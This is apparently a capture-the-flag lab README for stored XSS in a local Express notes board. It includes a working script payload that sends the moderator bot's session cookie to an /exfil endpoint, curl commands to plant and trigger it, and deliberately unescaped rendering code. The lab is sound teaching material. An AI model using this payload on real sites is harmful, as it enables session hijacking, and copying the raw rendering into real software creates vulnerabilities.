# Stored XSS — Easy

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Easy — zero output encoding, persisted

## Objective

NoteDrop is a public notes board — anyone can post, anyone can read.
Notes are stored and rendered with no encoding at all. Get a moderator
reviewing the board to leak their session cookie.

Flag: `FLAG{stored_xss_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11101
```

Visit: `http://localhost:11101`

## Why this is worse than reflected XSS

A reflected payload only fires for whoever clicks your crafted link.
A **stored** payload sits on the page itself — it fires for *every*
visitor, including ones you never had to trick into clicking anything.
Here, that's simulated by "flagging the board for review": a moderator
(the same jsdom bot pattern from Lab 1, with its own real session
cookie) visits the board on their own, with no URL from you involved at
all — because your payload is already there waiting.

## Tools to Use

- **Burp Suite** (Repeater) — to post notes and inspect how they're
  rendered on `/notes`
- **curl** — to post the payload and trigger/poll the review

## Hints

1. Post a plain note first and view `/notes` — where does your text land
   in the HTML?
2. Post a note containing HTML tags. Do they render as tags, or as
   escaped text?
3. A stored `<script>` tag executes for anyone who loads the page —
   including a moderator bot that's about to visit with their own
   cookie.

## Curl Hints

```bash
# Post the payload note:
curl -s -X POST http://localhost:11101/notes \
  --data-urlencode 'content=<script>fetch("/exfil?stolen="+document.cookie)</script>'

# Confirm it's stored unescaped:
curl -s http://localhost:11101/notes | grep -o '<script>.*</script>'

# Trigger the moderator bot, then poll for the solve:
curl -s http://localhost:11101/flag-for-review
sleep 2
curl -s http://localhost:11101/check-solve
```

## What's Actually Happening (read after solving)

```js
app.post('/notes', (req, res) => {
  const content = (req.body && req.body.content) || '';
  notes.push({ content });          // 🚨 stored exactly as submitted
});

app.get('/notes', (req, res) => {
  const list = notes.map(n => `<div class="note">${n.content}</div>`);  // 🚨 rendered raw
});
```

Every visitor to `/notes` — including moderators, admins, or anyone else
with a more privileged session than yours — executes whatever was
stored. The fix is identical in principle to reflected XSS (context-aware
output encoding at render time), but the impact is categorically worse:
one successful post compromises every future viewer until the note is
removed, not just whoever clicks one link.
